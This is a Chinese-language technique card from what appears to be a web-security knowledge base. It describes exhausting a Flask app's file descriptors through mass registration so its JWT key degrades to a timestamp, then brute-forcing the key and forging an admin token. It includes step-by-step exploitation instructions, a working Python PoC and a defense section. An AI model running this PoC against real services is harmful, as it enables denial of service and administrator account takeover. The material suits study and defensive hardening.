---
id: web-generic-jwt-dev-random-fd-exhaustion-timestamp-bruteforce
title: 注册时打开 /dev/random 不关闭 + ulimit 偏小：耗尽文件描述符使 JWT 密钥退化为 10 位时间戳并离线爆破
type: scenario
domain: web
path: web/generic/jwt
technique: jwt-secret-fd-exhaustion-timestamp-degrade-bruteforce
tags:
- jwt
- random
- fd-exhaustion
- entropy
- brute-force
- flask
- python
- auth
- hmac
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1156
  verified_at: '2026-12-13T12:49:15+08:00'
  notes: 已对照原文源码与关键截图核对：批量注册耗尽ulimit后/proc随机源打开失败致JWT密钥退化为10位时间戳、pyjwt逐秒爆破命中与伪造is_admin令牌链路一致
url: /docs/web/generic/jwt/web-generic-jwt-dev-random-fd-exhaustion-timestamp-bruteforce/
draft: false
kb_aliases:
- /dev/random 文件描述符耗尽
- JWT 密钥退化时间戳
- ulimit 2048 注册耗尽
- 随机密钥变弱
- 注册接口句柄泄露
- HS256 时间戳爆破
---

# 一句话结论

当应用在**每次注册**时 `open("/dev/random")` 取随机数拼进 JWT HMAC 密钥、却把文件对象存进用户属性永不关闭，而进程 `ulimit -n` 只有 2048 时，攻击者批量注册几千个账号即可耗尽文件描述符：此后 `open` 抛异常被吞掉，JWT 密钥退化为仅 10 位 Unix 时间戳（秒）。攻击者注册一个探测账号、拿到其合法 JWT，即可在注册时刻附近枚举时间戳离线爆破出 HS256 密钥，再签发 `is_admin=1` 的令牌接管后台。

# 原理

- **密钥构造**：示例代码中 `User.__init__` 调 `setSecret()`：`secret = str(time.time())[0:10] + handle.read(22).hex()`。前 10 位是注册时刻的 Unix 秒级时间戳，后 44 位是 `/dev/random` 读 22 字节的十六进制，熵约 176 bit，正常不可爆破。
- **句柄泄露**：`handler()` 执行 `self.handle = open("/dev/random", "rb")` 后从不 `close`；每个注册用户持有一个常驻 FD。`ulimit -n 2048` 限制的是**进程**同时打开的文件描述符总数（含 socket、模板、日志等），注册约 2000 个用户后进程就再打不开新文件。
- **熵退化**：`setSecret` 的 `try/except` 捕获 `Too many open files` 异常并只打印一条消息，`secret` 保留已拼上的时间戳；于是该用户的 JWT 密钥变成 10 位十进制数，空间只有约 10^10，且攻击者知道注册的大致时间，实际只需枚举前后若干秒。
- **验证与伪造**：注册后返回的 Token 是 base64 的 `{"name": <user>, "secret": <HS256 JWT>}`；内层 JWT 的密钥就是退化后的时间戳。用 pyjwt 逐秒尝试 `jwt.decode(token, key=<timestamp>)`，`InvalidSignatureError` 表示不对，其余（过期等）异常即密钥正确。拿到密钥后可签发 `{"name": <user>, "is_admin": "1"}`，外层 `name` 填同一用户（服务端用 `user[name].secret` 校验内层 JWT），即可通过只检查 `is_admin` 的鉴权。
- **时区提示的意义**：服务端 `/etc/timezone` 为 UTC 时，`str(time.time())` 与攻击者本地 UTC 时间一致，把爆破窗口缩到几十秒；非 UTC 时需要加上偏移。
- **副作用**：FD 耗尽后模板渲染等需要打开文件的请求也会失败；可先用伪造令牌调用删除用户接口清掉批量注册的账号、释放 FD，再继续操作。
- **为什么成立**：安全强度取决于密钥熵的最小值，而不是设计时的拼接长度；任何“随机源打开失败时降级到低熵值”的容错逻辑都会把密钥强度拉低到可爆破水平。

# 触发条件

- JWT 使用 HS256 等对称算法，密钥由“时间戳/可预测值 + 随机数”拼接，且随机部分在失败时可缺失。
- 每次注册（或每次会话）打开 `/dev/random`、`/dev/urandom` 等文件且不关闭，进程 `ulimit -n` 有限（如 2048）。
- 注册接口无需鉴权、无频率限制，攻击者可注册足量账号；注册后能拿到自己的合法 JWT（响应 Set-Cookie / JSON）。
- 鉴权只校验 JWT 内 `is_admin`/`role` 声明，配合外层 token 中的用户名从服务端取对应密钥校验。
- 攻击者能估计注册时刻（时区提示、响应 Date 头等），把密钥枚举空间缩到可接受范围。

# 利用步骤

1. **确认密钥结构**：注册两个账号，取回 Token 解码，观察内层 JWT 与注册时间；若密钥含随机部分，检查注册是否打开随机源文件（源码/行为）。
2. **耗尽 FD**：用脚本连续注册数千个账号（名字可用 `admin{i}` 一类批量生成），直到注册仍成功但服务端日志出现 `Too many open files` 或行为变化；观察响应耗时/状态判断随机源是否已打不开。
3. **注册探测账号**：FD 耗尽后注册一个已知名字的账号，记录本地 UTC 时间与返回的 Token。
4. **爆破时间戳密钥**：对内层 JWT 用 pyjwt 枚举注册时刻前后 N 秒的时间戳字符串（如 `str(int(t))`），命中的 key 即可签名验证通过。
5. **签发管理员令牌**：用命中的时间戳为密钥，签 `{"name": "probe", "is_admin": "1"}`；把 `{"name": "probe", "secret": <inner>}` 做 base64 作为 Cookie Token。
6. **清理与利用**：用伪造令牌调用删除用户接口移除批量账号释放 FD，再访问仅管理员可用的功能（模板编辑、命令执行等）。
7. **验证**：对受保护接口发请求，确认返回管理员结果；记录时间戳 key、伪造 Token 与响应作为证据。

# PoC

```python
import base64, json, time, requests, jwt

BASE = "http://target"

# 1) 批量注册耗尽文件描述符（数量按 ulimit 与已占用 FD 调整）
for i in range(1, 2049):
    requests.post(BASE + "/register", json={"username": f"junk{i}", "password": "p"})

# 2) 注册探测账号并取回 Token
r = requests.post(BASE + "/register", json={"username": "probe", "password": "p"})
r = requests.post(BASE + "/login", json={"username": "probe", "password": "p"})
token_b64 = r.headers["Set-Cookie"].split("Token=")[1].split(";")[0]
info = json.loads(base64.b64decode(token_b64))
inner = info["secret"]
name = info["name"]

# 3) 枚举注册时刻前后的 10 位时间戳作为 HS256 key
now = int(time.time())
key_found = None
for ts in range(now - 300, now + 300):
    try:
        jwt.decode(inner, str(ts), algorithms=["HS256"])
        key_found = str(ts)
        break
    except jwt.InvalidSignatureError:
        continue
    except Exception:
        key_found = str(ts)   # 过期等异常也说明签名正确
        break
assert key_found, "key not found"

# 4) 伪造 is_admin=1 的令牌
forged_inner = jwt.encode({"name": name, "is_admin": "1"}, key_found, algorithm="HS256")
forged = base64.b64encode(json.dumps({"name": name, "secret": forged_inner}).encode()).decode()
print("Token=" + forged)
```

# 变体与关联

- 弱密钥爆破通用手法：[[web-generic-jwt-weak-hmac-key-bruteforce]]（字典爆破弱口令 secret）、[[web-generic-jwt-go-mathrand-derived-secret-forgery]]（math/rand 种子派生密钥的可预测性）——本卡的增量是“通过资源耗尽让随机源不可用，使密钥主动退化到时间戳”。
- 同类资源耗尽：以连接/句柄泄露挤占 `ulimit -n` 的思路也适用于挤掉日志、会话、模板缓存等依赖 open 的功能，制造降级或拒绝服务（本卡利用点是密钥熵）。
- 变体：随机源换成 `/dev/urandom` 同理（失败同样降级）；密钥若为“时间戳 + 计数器”，可枚举计数器；外层 token 若直接用 name=admin 而服务端用 admin 的密钥校验，则无法伪造（需内层用同名用户密钥校验，本文即如此）。
- 边界：`ulimit -n` 很大（如 65535）或每次用完即 close、随机源打开失败直接拒绝注册/抛错时，该链不成立；注册有频率限制或需邀请码时需另找批量注册途径。

# 检测与防御

- 修复：随机源文件用 `with open(...)` 即用即关，或直接 `os.urandom(22)` 不占用持久 FD；注册失败时不要让密钥降级，应拒绝创建账号或使用强随机兜底。
- 加固：进程 `ulimit -n` 合理设置并监控 FD 使用率；注册/会话接口限速与验证码；JWT 密钥使用独立的高熵配置项，不从运行时拼接。
- 检测：短时间内大量注册（同 IP/同模式用户名）；进程 FD 数接近 `ulimit`；JWT 密钥疑似纯数字时间戳（服务端日志中签名错误大量出现对应枚举尝试）；异常 `Too many open files` 日志。
- 响应：发现密钥退化后立即轮换 JWT 密钥、强制失效全部令牌，清理异常账号并修复句柄泄露。
